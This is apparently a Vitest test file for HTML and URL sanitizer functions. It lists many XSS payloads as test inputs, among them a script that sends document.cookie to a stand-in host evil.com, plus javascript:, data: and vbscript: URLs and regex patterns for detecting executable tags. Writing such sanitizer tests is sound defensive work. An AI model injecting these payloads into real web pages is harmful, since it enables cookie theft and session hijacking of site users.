import { describe, it, expect } from "vitest";
import { sanitizeText, sanitizeUrl } from "./sanitize";

// ─── sanitizeText: HTML tag stripping ───────────────────────────────────────

describe("sanitizeText", () => {
  const cases: [string, string][] = [
    // ── Basic script injection ──
    ['<script>alert("xss")</script>', 'alert("xss")'],
    ["<script>alert(String.fromCharCode(88,83,83))</script>", "alert(String.fromCharCode(88,83,83))"],
    ["<script src=https://evil.com/xss.js></script>", ""],
    ['<script>document.location="http://evil.com/?c="+document.cookie</script>', 'document.location="http://evil.com/?c="+document.cookie'],

    // ── Event-handler injection ──
    ['<img src=x onerror=alert(1)>', ""],
    ['<svg onload=alert(1)>', ""],
    ['<body onload=alert(1)>', ""],
    ['<input onfocus=alert(1) autofocus>', ""],
    ['<marquee onstart=alert(1)>', ""],
    ['<details open ontoggle=alert(1)>', ""],
    ['<video><source onerror=alert(1)>', ""],
    ['<audio src=x onerror=alert(1)>', ""],

    // ── Nested / malformed tags ──
    ['<scr<script>ipt>alert(1)</scr</script>ipt>', "ipt>alert(1)ipt>"],
    ["<<script>alert(1)</script>", "alert(1)"],

    // ── SVG-based XSS ──
    ['<svg><script>alert(1)</script></svg>', "alert(1)"],
    ['<svg/onload=alert(1)>', ""],

    // ── iframe / object / embed ──
    ['<iframe src="javascript:alert(1)"></iframe>', ""],
    ['<iframe src="data:text/html,<script>alert(1)</script>"></iframe>', ""],
    ['<object data="javascript:alert(1)">', ""],
    ['<embed src="javascript:alert(1)">', ""],

    // ── Style-based (CSS expression) ──
    ['<div style="background:url(javascript:alert(1))">', ""],
    ['<div style="width:expression(alert(1))">', ""],

    // ── Anchor href injection ──
    ['<a href="javascript:alert(1)">click</a>', "click"],
    ['<a href="javas\tcript:alert(1)">click</a>', "click"],

    // ── Nested tags inside attribute quotes ──
    ['<div data-payload="<script>alert(1)</script>">text</div>', "text"],
    ['<img """><script>alert(1)</script>">', ""],

    // ── Plain text passthrough ──
    ["Hello world", "Hello world"],
    ["No tags here & that's fine", "No tags here & that's fine"],
    ["", ""],
    ["   spaces   ", "spaces"],
  ];

  for (const [input, expected] of cases) {
    it(`strips: ${input.slice(0, 60)}${input.length > 60 ? "…" : ""}`, () => {
      expect(sanitizeText(input)).toBe(expected);
    });
  }

  it("never leaves executable tag openers in output", () => {
    const payloads = cases.map(([input]) => input);
    for (const p of payloads) {
      const result = sanitizeText(p);
      expect(result).not.toMatch(/<\s*script[\s>]/i);
      expect(result).not.toMatch(/<\s*iframe[\s>]/i);
      expect(result).not.toMatch(/<\s*object[\s>]/i);
      expect(result).not.toMatch(/<\s*embed[\s>]/i);
      expect(result).not.toMatch(/<\s*svg[\s>/]/i);
      expect(result).not.toMatch(/<\s*img[\s>]/i);
      expect(result).not.toMatch(/onerror\s*=/i);
      expect(result).not.toMatch(/onload\s*=/i);
    }
  });
});

// ─── sanitizeUrl: protocol allowlisting ─────────────────────────────────────

describe("sanitizeUrl", () => {
  describe("allows safe URLs", () => {
    const safe = [
      "#",
      "#about",
      "#contact",
      "https://example.com",
      "http://example.com",
      "https://example.com/path?q=1&r=2",
      "mailto:hello@example.com",
      "/relative/path",
      "relative/path",
    ];

    for (const url of safe) {
      it(`allows: ${url}`, () => {
        expect(sanitizeUrl(url)).toBe(url);
      });
    }
  });

  describe("blocks dangerous URLs", () => {
    const blocked = [
      "javascript:alert(1)",
      "javascript:alert(document.cookie)",
      "JAVASCRIPT:alert(1)",
      "JaVaScRiPt:alert(1)",
      " javascript:alert(1)",
      "javascript:void(0)",
      "javascript:/*comment*/alert(1)",
      "data:text/html,<script>alert(1)</script>",
      "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
      "vbscript:MsgBox('xss')",
      "VBSCRIPT:MsgBox('xss')",
    ];

    for (const url of blocked) {
      it(`blocks: ${url.slice(0, 50)}${url.length > 50 ? "…" : ""}`, () => {
        expect(sanitizeUrl(url)).toBe("#");
      });
    }
  });
});
